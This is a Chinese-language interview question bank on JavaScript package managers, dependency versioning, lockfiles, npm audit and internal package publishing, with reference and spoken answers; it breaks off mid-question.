# 包管理与供应链安全面试题

> 本题库共收录 **93** 道面试题（基础 26 / 进阶 27 / 深入 21 / 架构 19）。
> 本文件收录包管理（Package Management）与供应链安全（Supply Chain Security）相关面试题，目标题量 30 道。
> 题型覆盖：概念题、代码分析题、场景设计题、系统设计题、工程化题、安全题、性能优化题、综合开放题。
> 难度覆盖：基础、进阶、深入、架构。
> 每道题除标准参考答案外，另附**口头回答版**，便于面试时快速组织语言。

## 目录

- [基础题](#basic)
- [进阶题](#advanced)
- [深入题](#proficient)
- [架构题](#architect)

---

## 基础题（11 道）{#basic}

<a id="FB-23-CO-B-001"></a>
### FB-23-CO-B-001：npm、yarn 与 pnpm 的核心区别是什么？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm、yarn、pnpm、包管理器、node_modules
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
请对比 npm、yarn（Classic/Berry）与 pnpm 三家主流包管理器在依赖安装、磁盘占用、node_modules 结构等方面的核心差异。

**参考答案**：

| 维度 | npm | yarn Classic | yarn Berry（PnP/Plug'n'Play） | pnpm |
|------|-----|--------------|-------------------------------|------|
| 依赖存储 | 每个项目独立 `node_modules` | 每个项目独立，扁平化 | 全局缓存 + `.pnp.cjs` 映射 | 全局 content-addressable store |
| 结构 | 嵌套 / 部分扁平（v5+） | 扁平化 | 无 `node_modules`，以 zip 缓存 | 严格的软链 / hard link 结构 |
| 磁盘占用 | 大，重复多 | 较大 | 小 | 最小，依赖不重复 |
| 安装速度 | 一般 | 较快 | 快 | 很快 |
| lockfile | `package-lock.json` | `yarn.lock` | `yarn.lock` + `.pnp.cjs` | `pnpm-lock.yaml` |
| workspace | 支持 | 支持 | 支持 | 支持 |
| 幽灵依赖 | 容易出现 | 容易出现 | 基本杜绝 | 基本杜绝 |

- **npm**：生态最成熟，v5 引入 `package-lock.json`，v7 支持 workspaces，v9 调整 lockfile 格式。默认会尽量提升依赖，容易产生 phantom dependencies。
- **yarn Classic**：引入 lockfile 和离线缓存，扁平化 `node_modules` 提升了安装速度，但同样存在幽灵依赖问题。
- **yarn Berry**：默认 PnP 模式，不复制文件到 `node_modules`，通过 `.pnp.cjs` 直接映射到全局 zip 缓存；`nodeLinker: node-modules` 可回退传统结构。
- **pnpm**：使用全局 store 和硬链接，项目内只保留直接依赖的可见性，依赖树严格，节省磁盘、避免幽灵依赖。

最佳实践：
- 大型 Monorepo 优先考虑 pnpm + workspace。
- 需要兼容旧工具链时可选 yarn Classic 或 npm。
- 想极致去重并杜绝幽灵依赖可尝试 yarn Berry PnP。

**评分维度**：
- 能说出三种包管理器在存储/结构上的差异（40%）
- 能解释 lockfile、workspace、幽灵依赖等关键概念（30%）
- 能给出选型建议（30%）

**常见错误**：
- 认为 yarn 只是 npm 的换皮，忽略 lockfile、PnP、缓存等差异。
- 认为 pnpm 只是“快”，没理解其 content-addressable store 与 hard link 机制。
- 混淆 yarn Classic 与 yarn Berry（PnP）的 node_modules 行为。

**延伸追问**：
- 为什么 pnpm 能解决 phantom dependencies？
- yarn Berry 的 PnP 模式对 IDE、Jest、Docker 构建有什么影响？

**相关题目**：
- [FB-23-CO-B-007 什么是幽灵依赖](#FB-23-CO-B-007)
- [FB-23-CO-A-010 node_modules 结构差异](#FB-23-CO-A-010)

**参考资源**：
- [npm Docs - About npm](https://docs.npmjs.com/about-npm)
- [pnpm Motivation](https://pnpm.io/motivation)
- [Yarn - Plug'n'Play](https://yarnpkg.com/features/pnp)

**口头回答版**：
> npm、yarn 和 pnpm 最大的区别在于怎么存依赖。npm 是每个项目一份 node_modules，v7 以后扁平化，但容易产生幽灵依赖。yarn Classic 也是传统 node_modules，但引入了 yarn.lock 和缓存。yarn Berry 默认走 PnP，不复制 node_modules，而是用一个 .pnp.cjs 映射到全局 zip 缓存。pnpm 用全局 store 加硬链接，项目里只放直接依赖，结构严格、省磁盘、没有幽灵依赖。大型 Monorepo 我一般会选 pnpm。

---

<a id="FB-23-CO-B-002"></a>
### FB-23-CO-B-002：`dependencies`、`devDependencies` 与 `peerDependencies` 有什么区别？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：package.json、dependencies、devDependencies、peerDependencies
**出现频率**：高频
**预计回答时长**：2-3 分钟

**题目描述**：
请说明 `package.json` 中 `dependencies`、`devDependencies` 与 `peerDependencies` 三者的区别、安装时机与使用场景。

**参考答案**：

- **`dependencies`**：运行时依赖，打包/部署后仍需存在。例如 `react`、`lodash`、`axios`。
- **`devDependencies`**：开发时依赖，通常不进入生产产物。例如 `webpack`、`jest`、`eslint`、`typescript`。
- **`peerDependencies`**：宿主依赖，表示“我的包需要与宿主项目共用某个依赖，请宿主自己安装”。例如 React 插件会把 `react` 声明为 peerDependency。

安装行为差异：

| 场景 | dependencies | devDependencies | peerDependencies |
|------|--------------|-----------------|------------------|
| `npm install` | 安装 | 安装 | 不自动安装（npm 7+ 默认安装，可关闭） |
| 生产包（`npm ci --production`） | 安装 | 不安装 | 安装（若声明） |
| 库发布 | 作为传递依赖 | 不传递 | 提醒宿主安装 |

`peerDependenciesMeta` 可标记可选 peer：

```json
{
  "peerDependencies": {
    "react": ">=16.8.0"
  },
  "peerDependenciesMeta": {
    "react": {
      "optional": true
    }
  }
}
```

最佳实践：
- 库作者别把框架本身放进 `dependencies`，否则会造成多版本共存。
- CLI/工具可放 `devDependencies`；运行时库必须放 `dependencies`。
- 用 `peerDependencies` 表达“插件需要宿主提供某依赖”的语义。

**评分维度**：
- 能准确区分三类依赖的语义（50%）
- 能说明安装时机和传递性（30%）
- 能举例说明 peerDependencies 的使用场景（20%）

**常见错误**：
- 认为 `devDependencies` 完全不会被安装到生产环境就掉以轻心，忽略 CI 中可能的误装。
- 把 React/Vue 等宿主依赖写进库的 `dependencies`，导致多版本冲突。
- 不清楚 npm 7+ 默认安装 peerDependencies 的行为变化。

**延伸追问**：
- 如果一个库把 `react` 放进 dependencies，会发生什么？
- `optionalDependencies` 和 `peerDependenciesMeta.optional` 有什么区别？

**相关题目**：
- [FB-23-CO-B-006 peerDependencies 的作用](#FB-23-CO-B-006)
- [FB-23-CO-P-019 依赖地狱与版本冲突](#FB-23-CO-P-019)

**参考资源**：
- [npm Docs - package.json](https://docs.npmjs.com/cli/v10/configuring-npm/package-json)
- [Node.js - peerDependencies](https://nodejs.org/en/blog/npm/peer-dependencies)

**口头回答版**：
> dependencies 是运行时依赖，打包后还要用；devDependencies 是开发工具，像 webpack、eslint；peerDependencies 是宿主依赖，意思是“我这是个插件，需要宿主项目自己安装 react”。如果库把 react 写进 dependencies，就可能和宿主版本冲突。npm 7 以后 peerDependencies 默认会安装，但库作者还是要正确声明。

---

<a id="FB-23-CO-B-003"></a>
### FB-23-CO-B-003：SemVer 版本号规则是什么？`^`、`~`、`*` 分别代表什么？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：SemVer、版本号、依赖范围、语义化版本
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
请解释 SemVer（Semantic Versioning）的版本号格式，以及 `^`、`~`、`*`、`>` 等范围符号的含义与实际匹配示例。

**参考答案**：

SemVer 格式为 `MAJOR.MINOR.PATCH`，例如 `2.3.1`：

- **MAJOR**：主版本号，做了不兼容的 API 修改时递增。
- **MINOR**：次版本号，做了向下兼容的功能新增时递增。
- **PATCH**：修订号，做了向下兼容的问题修复时递增。

常见范围符号：

| 符号 | 含义 | 示例 `2.3.1` 可匹配 |
|------|------|-------------------|
| `^2.3.1` | 兼容次要版本和补丁，允许 >= 2.3.1 < 3.0.0 | 2.3.1, 2.4.0 |
| `~2.3.1` | 只允许补丁更新，>= 2.3.1 < 2.4.0 | 2.3.2, 2.3.9 |
| `2.3.1` | 精确版本 | 仅 2.3.1 |
| `*` | 任意版本 | 任意 |
| `>=2.3.1 <3.0.0` | 显式范围 | 2.3.1, 2.9.9 |
| `^0.2.3` | 0.x 版本视为不稳定，只允许 >= 0.2.3 < 0.3.0 | 0.2.4 |
| `~0.2.3` | 0.x 时只允许 >= 0.2.3 < 0.3.0 | 0.2.4 |

注意：
- `^` 在 `0.x.x` 时等价于 `~`，因为 0.x 被视为不稳定 API。
- `~` 更保守，常用于只接受 bugfix 的场景。
- lockfile 会把实际解析版本固定下来，避免范围带来的不确定性。

最佳实践：
- 生产库推荐用 `^` 或精确版本。
- 对核心依赖可锁定精确版本，避免自动升级导致构建失败。
- 配合 lockfile 使用，既保留范围灵活性，又保证可复现构建。

**评分维度**：
- 能解释 MAJOR/MINOR/PATCH 含义（30%）
- 能区分 `^`、`~`、`*` 的匹配范围（40%）
- 能说明 0.x 版本的特殊性与最佳实践（30%）

**常见错误**：
- 认为 `^2.3.1` 会匹配到 `3.0.0`。
- 认为 `~` 和 `^` 完全一样。
- 忽视 0.x 版本下 `^` 的保守行为。

**延伸追问**：
- `package.json` 里写 `^1.2.3`，lockfile 里可能是什么版本？
- 如果某个依赖发布了不兼容的 minor 更新，如何快速回滚？

**相关题目**：
- [FB-23-CO-B-004 什么是 lockfile](#FB-23-CO-B-004)
- [FB-23-CA-P-022 依赖版本冲突分析](#FB-23-CA-P-022)

**参考资源**：
- [SemVer 官方规范](https://semver.org/lang/zh-CN/)
- [npm Docs - Semver](https://docs.npmjs.com/cli/v10/using-npm/semver)

**口头回答版**：
> SemVer 是语义化版本，格式 MAJOR.MINOR.PATCH。主版本不兼容改 API，次版本新增功能，补丁版本修 bug。`^2.3.1` 表示 >= 2.3.1 且 < 3.0.0，允许小版本和补丁；`~2.3.1` 表示 >= 2.3.1 且 < 2.4.0，只接受补丁；`*` 是任意版本。0.x 版本被认为不稳定，`^0.2.3` 其实只匹配 0.2.x。

---

<a id="FB-23-CO-B-004"></a>
### FB-23-CO-B-004：什么是 lockfile？为什么需要它？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：lockfile、package-lock.json、yarn.lock、pnpm-lock.yaml
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
请解释包管理器生成的 lockfile 是什么，它解决了什么问题？对比 npm、yarn、pnpm 的 lockfile 文件名与关键字段。

**参考答案**：

lockfile 是包管理器在解析依赖后生成的快照文件，记录了每个依赖的精确版本、下载地址、完整性校验值（integrity）以及依赖树结构。

解决的问题：

1. **构建可复现性**：`package.json` 中的版本范围允许灵活解析，lockfile 锁定实际版本，保证不同机器、不同时间安装结果一致。
2. **避免意外破坏**：防止依赖发布不兼容的 patch/minor 更新后，团队 CI 直接拉取到新版而失败。
3. **加速安装**：lockfile 已包含解析结果，安装时无需重新计算依赖树。
4. **安全审计**：可基于 lockfile 逐包校验 integrity，发现篡改。

三种 lockfile 对比：

| 包管理器 | 文件名 | 关键字段/特性 |
|----------|--------|--------------|
| npm | `package-lock.json` | `lockfileVersion`、`packages`、`dependencies`、`resolved`、`integrity` |
| yarn Classic | `yarn.lock` | 以依赖名+版本为 key，记录 `version`、`resolved`、`integrity` |
| yarn Berry | `yarn.lock` | 包含 `resolution`、`checksum`、`languageName`、`linkType` |
| pnpm | `pnpm-lock.yaml` | YAML 格式，`specifiers`、`dependencies`、`packages`、`resolution`、`integrity` |

最佳实践：
- lockfile 必须提交到 Git。
- 不要手动修改 lockfile，应通过包管理器命令更新。
- CI 中使用 `npm ci`、`yarn install --frozen-lockfile`、`pnpm install --frozen-lockfile` 保证严格一致。

**评分维度**：
- 能说明 lockfile 的核心作用（40%）
- 能列出至少 3 个解决的问题（30%）
- 能对比不同包管理器的 lockfile（30%）

**常见错误**：
- 认为 lockfile 只是“加快安装”，忽略可复现性和安全审计价值。
- 把 lockfile 加入 `.gitignore`。
- 在 CI 中使用 `npm install` 而非 `npm ci`，导致 lockfile 被意外更新。

**延伸追问**：
- `npm ci` 和 `npm install` 对 lockfile 的处理有什么区别？
- 如果 lockfile 和 package.json 不一致，应该怎么办？

**相关题目**：
- [FB-23-CO-A-012 lockfile 安全与完整性校验](#FB-23-CO-A-012)
- [FB-23-EN-A-016 CI 缓存策略](#FB-23-EN-A-016)

**参考资源**：
- [npm Docs - package-lock.json](https://docs.npmjs.com/cli/v10/configuring-npm/package-lock-json)
- [pnpm - pnpm-lock.yaml](https://pnpm.io/git#lockfiles)

**口头回答版**：
> lockfile 就是依赖安装后的快照，记录了每个包的具体版本、下载地址和完整性校验。因为 package.json 里写的版本是范围，比如 `^1.2.0`，不同时间安装可能装到不同版本，lockfile 就是锁定实际版本，保证大家装出来一样。npm 叫 package-lock.json，yarn 叫 yarn.lock，pnpm 叫 pnpm-lock.yaml。lockfile 一定要提交到 Git，CI 里要用 frozen-lockfile 安装。

---

<a id="FB-23-CO-B-005"></a>
### FB-23-CO-B-005：执行 `npm install` 后，node_modules 里发生了什么？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm install、依赖解析、node_modules、安装流程
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
请描述执行 `npm install` 时，包管理器从读取 `package.json` 到生成 `node_modules` 的完整流程。

**参考答案**：

以 npm 为例，安装流程大致如下：

1. **读取配置**：读取 `.npmrc`、环境变量、CLI 参数，确定 registry、代理、缓存目录等。
2. **解析 `package.json`**：收集 `dependencies`、`devDependencies`、`optionalDependencies`、`peerDependencies` 等声明。
3. **构建依赖树**：
   - 检查是否有 lockfile，有则优先按 lockfile 解析。
   - 没有 lockfile 则根据版本范围向 registry 查询可用版本。
   - 递归解析每个依赖的依赖，处理版本冲突（deduplication、hoist 等策略）。
4. **下载包**：从 registry 下载 tarball，写入本地缓存（如 `~/.npm`）。
5. **执行生命周期脚本**：按顺序运行 `preinstall`、`install`、`postinstall`、`preprepare`、`prepare`、`postprepare` 等。
6. **写入 `node_modules`**：将包解压/链接到项目 `node_modules`。
7. **生成/更新 lockfile**：如果是 `npm install`，会更新 `package-lock.json`；`npm ci` 则只按 lockfile 安装不更新。

关键命令对比：

```bash
npm install          # 解析并可能更新 lockfile
npm ci               # 严格按 lockfile 安装，清空 node_modules
npm install --package-lock-only  # 只更新 lockfile，不安装
```

安全注意：
- `postinstall` 脚本会在安装时执行任意代码，是供应链攻击常见入口。
- 可通过 `npm config set ignore-scripts true` 或 `--ignore-scripts` 临时禁用。

**评分维度**：
- 能按顺序描述安装主要阶段（40%）
- 能说明 lockfile 在解析中的作用（25%）
- 能提到生命周期脚本与安全风险（20%）
- 能区分 install 与 ci（15%）

**常见错误**：
- 只说“下载包到 node_modules”，忽略解析、缓存、生命周期脚本等阶段。
- 认为 `npm install` 和 `npm ci` 完全相同。
- 不知道 `postinstall` 脚本的安全风险。

**延伸追问**：
- `npm install` 时如何决定使用缓存还是重新下载？
- 为什么安装第三方包时会被执行恶意脚本？

**相关题目**：
- [FB-23-CO-B-004 什么是 lockfile](#FB-23-CO-B-004)
- [FB-23-SE-A-013 供应链攻击常见手段](#FB-23-SE-A-013)

**参考资源**：
- [npm Docs - npm install](https://docs.npmjs.com/cli/v10/commands/npm-install)
- [npm Docs - npm ci](https://docs.npmjs.com/cli/v10/commands/npm-ci)

**口头回答版**：
> 执行 npm install 时，先读取配置和 package.json，然后解析依赖树，有 lockfile 就按 lockfile，没有就向 registry 查版本并递归解析。接着下载包到本地缓存，执行 preinstall、install、postinstall 这些生命周期脚本，最后把包写到 node_modules 并更新 lockfile。npm ci 不同，它严格按 lockfile 装，不会更新 lockfile，而且会先清空 node_modules。要特别注意 postinstall 脚本，安装时就会执行代码，是供应链攻击的入口。

---

<a id="FB-23-CO-B-006"></a>
### FB-23-CO-B-006：`peerDependencies` 的作用是什么？什么情况下应该使用？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：peerDependencies、插件、宿主依赖、版本兼容
**出现频率**：高频
**预计回答时长**：2-3 分钟

**题目描述**：
请解释 `peerDependencies` 的设计目的，举例说明哪些类型的包应该使用它，以及 npm 7+ 对它的行为变化。

**参考答案**：

`peerDependencies` 用于表达“我的包需要宿主项目提供某个依赖，并且希望与宿主使用同一版本”。它最典型的场景是**插件/扩展库**：

- `react-router` 需要宿主项目安装 `react`。
- `eslint-plugin-react` 需要宿主项目安装 `eslint`。
- `webpack-loader` 需要宿主项目安装 `webpack`。

如果不使用 peerDependencies，而是把 `react` 写进 `dependencies`，会导致：

1. 插件自己安装一份 `react`，与宿主版本不一致。
2. 两个 React 实例同时存在，可能引发 Hook 规则错误、Context 失效等问题。
3. 包体积无谓增大。

npm 7+ 行为变化：

- npm 7 之前：peerDependencies 不会自动安装，缺失时只报警告。
- npm 7+：默认会自动安装 peerDependencies，若版本冲突则安装失败。
- 可通过 `--legacy-peer-deps` 回退旧行为，或通过 `peerDependenciesMeta` 标记可选。

```json
{
  "peerDependencies": {
    "react": ">=16.8.0 <19.0.0"
  },
  "peerDependenciesMeta": {
    "react": {
      "optional": true
    }
  }
}
```

最佳实践：
- 插件/工具库必须把宿主依赖声明为 peerDependencies。
- 对可选 peer，使用 `peerDependenciesMeta.optional`。
- 发布前用 `npm pack` 检查最终 package.json 是否正确。

**评分维度**：
- 能说明 peerDependencies 的“共用宿主依赖”语义（40%）
- 能举例说明使用场景（30%）
- 能说明 npm 7+ 的行为变化与应对（30%）

**常见错误**：
- 把 peerDependencies 当成普通 dependencies 使用。
- 不知道 npm 7+ 会自动安装 peerDependencies。
- 插件没有声明 peerDependencies，导致多版本冲突。

**延伸追问**：
- 如果两个插件对同一个 peerDependency 要求不同版本，npm 会怎么处理？
- `peerDependencies` 和 `optionalDependencies` 有什么本质区别？

**相关题目**：
- [FB-23-CO-B-002 dependencies 与 devDependencies](#FB-23-CO-B-002)
- [FB-23-CO-P-019 依赖地狱与版本冲突](#FB-23-CO-P-019)

**参考资源**：
- [npm Docs - peerDependencies](https://docs.npmjs.com/cli/v10/configuring-npm/package-json#peerdependencies)
- [Node.js - peerDependencies](https://nodejs.org/en/blog/npm/peer-dependencies)

**口头回答版**：
> peerDependencies 的意思是“我这个包需要宿主项目提供某个依赖，并且希望和宿主用同一个版本”。最典型的就是插件，比如 react-router 需要宿主安装 react。如果插件把 react 写进自己的 dependencies，就会多装一份 react，导致版本冲突、Context 失效。npm 7 之前 peerDependencies 不会自动安装，只报警告；npm 7 以后默认会自动安装，有冲突会报错，可以用 --legacy-peer-deps 或者 peerDependenciesMeta.optional 来处理。

---

<a id="FB-23-CO-B-007"></a>
### FB-23-CO-B-007：什么是幽灵依赖（phantom dependencies）？它有什么危害？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：phantom-dependencies、幽灵依赖、node_modules、依赖扁平化
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
请解释什么是 phantom dependencies（幽灵依赖），说明它是如何产生的，以及会带来哪些问题。哪些包管理器可以避免？

**参考答案**：

幽灵依赖指的是：项目代码中直接 `import` 了某个包，但这个包并没有在 `package.json` 的 `dependencies`/`devDependencies` 中显式声明。它之所以能运行，是因为被其他依赖间接安装到了 `node_modules` 顶层（hoisting），从而被项目代码“蹭到”。

产生原因：

- npm/yarn Classic 为了节省磁盘和路径长度，会把共享依赖提升到 `node_modules` 顶层。
- 例如项目依赖了 `A`，`A` 又依赖了 `B`，如果 `B` 被 hoisting 到顶层，项目代码就可以 `import 'B'`，即使 `package.json` 里没有 `B`。

危害：

1. **不可移植**：换一台机器、换一个包管理器、升级某个依赖后，B 可能被放到不同位置，代码直接报错 `Cannot find module`。
2. **隐式耦合**：项目与 B 的真实版本关系不可见，难以维护。
3. **安全风险**：无法对未声明的依赖做审计、更新、许可证检查。
4. **Monorepo 问题**：子包之间互相引用幽灵依赖，破坏隔离性。

避免方案：

- **pnpm**：使用严格的依赖隔离，只有直接依赖出现在项目 `node_modules` 顶层，间接依赖只能通过 `.pnpm` 访问。
- **yarn Berry PnP**：没有传统 `node_modules`，依赖必须通过 `.pnp.cjs` 显式映射。
- **ESLint 插件**：使用 `eslint-plugin-import` 的 `no-extraneous-dependencies` 规则检测未声明依赖。

最佳实践：
- 所有被代码直接引用的包都应在 `package.json` 中显式声明。
- 在 Monorepo 中开启 pnpm 的 `strict-peer-dependencies` 与依赖隔离。

**评分维度**：
- 能解释幽灵依赖的产生机制（40%）
- 能说明至少 3 个危害（30%）
- 能指出 pnpm/yarn Berry 如何避免（30%）

**常见错误**：
- 把幽灵依赖和循环依赖混淆。
- 认为只要代码能跑就没问题。
- 不知道 pnpm 的严格依赖树如何杜绝幽灵依赖。

**延伸追问**：
- pnpm 为什么能做到没有幽灵依赖？它的 node_modules 结构长什么样？
- 如何扫描并修复项目中的幽灵依赖？

**相关题目**：
- [FB-23-CO-B-001 npm/yarn/pnpm 区别](#FB-23-CO-B-001)
- [FB-23-CO-A-010 node_modules 结构差异](#FB-23-CO-A-010)

**参考资源**：
- [pnpm - Phantom dependencies](https://pnpm.io/next/blog/2020-05-27/flat-node-modules-is-not-the-only-way)
- [Rush Stack - Phantom dependencies](https://rushstack.io/pages/advanced/phantom_deps/)

**口头回答版**：
> 幽灵依赖就是代码里直接 import 了一个包，但 package.json 里并没有声明它。它之所以能用，是因为 npm 和 yarn Classic 会把间接依赖提升到 node_modules 顶层。问题是这个包什么时候被提升、什么版本都不受你控制，换个环境可能就找不到了，也不好做安全审计。pnpm 和 yarn Berry 的 PnP 能避免这个问题，因为它们不会让间接依赖随随便便就被顶层代码引用。

---

<a id="FB-23-CO-B-008"></a>
### FB-23-CO-B-008：`npm audit` 是什么？如何用它做依赖安全审计？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm audit、依赖审计、安全漏洞、CVE
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
请介绍 `npm audit` 的作用、输出解读以及修复流程。它的局限性是什么？

**参考答案**：

`npm audit` 是 npm 内置的依赖安全审计工具，它会将 lockfile 中的依赖树与 npm Security Advisory 数据库比对，列出已知漏洞（CVE），并给出严重等级（critical/high/moderate/low）和修复建议。

常用命令：

```bash
npm audit                      # 扫描所有依赖
npm audit --audit-level=high   # 只显示 high 及以上
npm audit fix                  # 自动升级补丁版本和小版本
npm audit fix --force          # 强制升级，可能破坏兼容性
npm audit --json               # 输出 JSON，便于 CI 集成
```

输出关键字段：

- `Severity`：漏洞等级（critical / high / moderate / low）。
- `Vulnerable Versions`：受影响的版本范围。
- `Patched Versions`：已修复的版本。
- `Dependency Of`：漏洞位于哪条依赖路径上。
- `Exploitability`：是否已有公开利用方式。

修复流程：

1. 运行 `npm audit` 查看漏洞报告。
2. 优先处理 critical/high 漏洞。
3. 尝试 `npm audit fix` 自动修复补丁级问题。
4. 对无法自动修复的，手动升级依赖或寻找替代方案。
5. 在 CI 中集成 `npm audit --audit-level=high` 或 `audit-ci` 等工具。

局限性：

- 只能发现已收录到 npm advisory 的漏洞，0-day 无法覆盖。
- 对开发依赖（devDependencies）的漏洞可能误报或忽略。
- 自动修复可能引入破坏性变更。
- 不分析代码实际是否调用了漏洞函数（需结合 SCA 工具）。

最佳实践：
- 将 `npm audit` 加入 CI pipeline，设置阈值阻断构建。
- 对 false positive 建立豁免清单。
- 结合 Snyk、Dependabot、OSV 等工具做更全面扫描。

**评分维度**：
- 能说明 npm audit 的基本原理和命令（40%）
- 能解读输出并给出修复流程（30%）
- 能指出局限性和替代工具（30%）

**常见错误**：
- 认为 `npm audit` 能发现所有安全问题。
- 盲目使用 `npm audit fix --force` 导致项目崩溃。
- 忽视 devDependencies 的漏洞风险。

**延伸追问**：
- 如何在 CI 中安全地使用 `npm audit`？
- 如果某个漏洞没有补丁版本，你会怎么处理？

**相关题目**：
- [FB-23-SE-A-013 供应链攻击常见手段](#FB-23-SE-A-013)
- [FB-23-SD-R-025 供应链安全防御体系](#FB-23-SD-R-025)

**参考资源**：
- [npm Docs - npm audit](https://docs.npmjs.com/cli/v10/commands/npm-audit)
- [npm Security Advisories](https://www.npmjs.com/advisories)

**口头回答版**：
> npm audit 是 npm 自带的依赖安全扫描工具，它会把 lockfile 里的依赖和 npm 的漏洞数据库比对，列出已知 CVE 漏洞和修复建议。常用命令有 npm audit、npm audit fix、npm audit --json。输出会显示漏洞等级、影响版本、依赖路径。修复时先处理 high 和 critical，尝试自动修复，不行就手动升级。但它只能发现已收录的漏洞，自动修复也可能带来破坏性变更，CI 里要结合阈值使用，也可以配合 Snyk、Dependabot。


---

<a id="FB-23-SD-B-002"></a>
### FB-23-SD-B-002：设计团队内部 npm 包的发布流程与版本策略

**题型**：系统设计题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm 发布、SemVer、changesets、dist-tag、CI/CD
**出现频率**：高频
**预计回答时长**：8-15 分钟

**题目描述**：
团队要维护一个内部 UI 组件库并发布到私有 registry，供 30+ 项目使用。请设计发布流程与版本策略，覆盖：版本号规则、分支与发布触发、变更日志生成、预发布与回滚。

**参考答案**：

1. **版本策略（SemVer）**：breaking 升 major、新增能力升 minor、修复升 patch；预发布用 `1.2.0-beta.1`，通过 dist-tag 管理通道：`latest`（默认）、`beta`（试用）、必要时 `next`。下游用 `^` 范围引用，只有 minor/patch 会被自动升级，breaking 必须显式升版本。

2. **分支模型**：`main` 受保护，功能分支提 PR，CI 通过 + CR 后合入；发布只允许 CI 执行，禁止开发者本地 `npm publish`。

3. **变更管理（changesets）**：每个有用户影响的 PR 必须附带 `.changeset` 文件，声明 bump 级别与中文/英文说明；发布时由 CI 自动汇总多个 changeset、统一升级版本号并生成 CHANGELOG，避免人工写版本号与遗漏变更说明。

4. **发布流水线**：`lint → test → build → npm version → npm publish（带 --provenance 与 2FA）→ git tag → 内部通知`，任一步失败即终止且不产生半成品状态。

5. **回滚策略**：发现问题优先发 patch 修复；需要立即止血时用 `npm dist-tag` 把 `latest` 指回上一个稳定版本 + `npm deprecate` 问题版本并附说明。**不 unpublish**——72 小时窗口限制之外无法执行，且会打碎下游 lockfile 与企业代理缓存中已固化的版本。

**评分维度**：
- SemVer 与 dist-tag 通道设计（30%）
- changesets 自动化版本与 CHANGELOG（25%）
- 发布只能走 CI 的纪律与流水线设计（25%）
- 回滚手段正确（dist-tag 回指而非 unpublish）（20%）

**常见错误**：
- 开发者本地手动 `npm publish`，跳过 CI 测试与构建，发布内容不可追溯，出问题无法复现发布现场。
- 出问题直接 `npm unpublish`，下游 lockfile 里固化的版本号解析不到包，所有重装依赖的项目 CI 全红。
- 破坏性改动只升 minor，下游 `^` 范围依赖自动升级后生产环境直接崩溃，破坏 SemVer 契约。

**延伸追问**：
- 如果候选人答对了，可追问：如何在发布前自动检测本次改动是否包含 breaking change（API 快照对比、类型 diff）？
- 如果候选人答错了，可引导：`latest` dist-tag 和版本号是什么关系？为什么回滚改 tag 比改版本号快？

**相关题目**：
- [FB-23-CO-B-003 SemVer 版本号规则是什么](#FB-23-CO-B-003)
- [FB-23-CO-B-004 什么是 lockfile？为什么需要它](#FB-23-CO-B-004)

**参考资源**：
- [changesets 官方文档](https://github.com/changesets/changesets)
- [npm Docs - dist-tag](https://docs.npmjs.com/cli/v10/commands/npm-dist-tag)

**口头回答版**：
> 版本策略走 SemVer：breaking 升 major，功能升 minor，修复升 patch，预发布用 beta 通道的 dist-tag 隔离。流程上每个 PR 带 changeset 声明变更级别，发布时 CI 自动汇总升版本、生成 CHANGELOG、publish 并打 tag，禁止本地手动发布。回滚分两层：能等就发 patch 修复，要立刻止血就把 latest tag 指回旧版本并 deprecate 问题版本，绝对不用 unpublish，那会把下游 lockfile 全部打碎。
---

<a id="FB-23-SD-B-003"></a>
### FB-23-SD-B-003：设计公司内部工具函数库的打包与发布方案

**题型**：系统设计题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm 发布、ESM、CJS、tree-shaking、exports
**出现频率**：高频
**预计回答时长**：8-15 分钟

**题目描述**：
设计一个公司通用工具函数库（日期、格式化、校验等约 80 个函数）的打包与发布方案。要求：同时支持 ESM 与 CJS 消费方、支持 tree-shaking、提供 TypeScript 类型、发布内容最小化。

**参考答案**：

1. **双格式产物**：ESM（`dist/esm/*.mjs`）+ CJS（`dist/cjs/*.cjs`），用 `exports` 字段声明条件入口：

```json
{
  "name": "@company/utils",
  "type": "module",
  "main": "./dist/cjs/index.cjs",
  "module": "./dist/esm/index.mjs",
  "types": "./dist/types/index.d.ts",
  "exports": {
    ".": {
      "types": "./dist/types/index.d.ts",
      "import": "./dist/esm/index.mjs",
      "require": "./dist/cjs/index.cjs"
    }
  },
  "sideEffects": false,
  "files": ["dist"]
}
```

2. **tree-shaking 友好**：源码按函数拆模块（一个函数一个文件），入口只做 re-export；产物**保留模块粒度不做单文件 bundle**；`sideEffects: false` 告诉 bundler 安全摇树。工具函数库恰好适合纯函数无副作用的假设。

3. **类型声明**：`tsc --emitDeclarationOnly` 输出 `.d.ts` 到 `dist/types`，`exports` 里 `types` 条件必须放在最前。

4. **依赖处理**：运行时依赖（如 dayjs）声明进 `dependencies` 由消费方安装，不打进产物；构建用 tsup 或 rollup，库自身的 TS/构建工具在 `devDependencies`。

5. **发布前校验**：`files` 白名单只发 `dist`；用 `publint` + `@arethetypeswrong/cli`（attw）校验 exports 与类型在各种解析模式下都能正确解析；`prepublishOnly` 钩子强制跑完整构建与测试。

**评分维度**：
- exports 条件入口配置正确（types 优先、import/require 分离）（30%）
- tree-shaking 友好的产物组织（25%）
